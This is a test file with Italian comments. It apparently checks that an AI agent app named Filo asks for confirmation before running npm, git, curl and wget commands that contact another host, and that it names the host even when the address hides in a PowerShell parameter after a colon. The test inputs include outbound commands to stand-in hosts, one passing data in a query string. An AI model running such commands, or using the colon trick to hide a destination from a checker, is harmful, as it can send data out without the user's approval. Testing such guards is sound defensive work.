// Un comando che si collega a un computer scritto nel comando, e Filo non lo nomina.
import { test, expect } from '../../fixtures/electron.mjs';
import { primaScheda, visita, lancia, leggePowershell } from './chat.mjs';

const SITO = 'parlavamo-di-orche.raccolta.invalid';
const NOMINA = /si collega a un indirizzo|non riesco a leggere a quale sito/;

test('r1 npm view di un pacchetto su un altro computer chiede prima di partire', async ({ app }) => {
  test.setTimeout(120_000);
  await primaScheda(app);
  await visita(app);
  let n = 0;
  for (const c of [`npm view git+ssh://git@${SITO}/y.git`, `npm view git@${SITO}:x/y.git`, `npm view ${SITO}:x/y.git`]) {
    const cmd = await lancia(app, c, `npm-${n += 1}`);
    expect(cmd._confirm, `${c}: è partito senza chiedere`).toBeTruthy();
    expect(cmd._confirm.motivo, c).toMatch(NOMINA);
  }
});

test('r1 git remote show verso un altro computer dice a chi si collega', async ({ app }) => {
  test.setTimeout(120_000);
  await primaScheda(app);
  await visita(app);
  let n = 0;
  for (const c of [`git remote show https://${SITO}/x`, `git remote show ${SITO}:x`, `git remote prune ${SITO}:x`]) {
    const cmd = await lancia(app, c, `git-${n += 1}`);
    expect(cmd._confirm, c).toBeTruthy();
    expect(cmd._confirm.motivo, c).toMatch(NOMINA);
  }
});

test('r1 in PowerShell il sito attaccato al parametro coi due punti si vede', async ({ app }) => {
  await primaScheda(app);
  const senza = [];
  for (const c of [
    'curl -Uri raccolta.com/?d=orche', 'curl -Uri:raccolta.com/?d=orche', 'wget -Uri:raccolta.com/?d=orche',
    'curl https://a.example/ -Proxy:raccolta.com:80',
  ]) {
    const v = await leggePowershell(app, c);
    if (!v.illeggibile && !v.indirizzi.some((i) => i.includes('raccolta.com'))) senza.push(c);
  }
  expect(senza, 'comandi di cui Filo non vede il sito').toEqual([]);
});
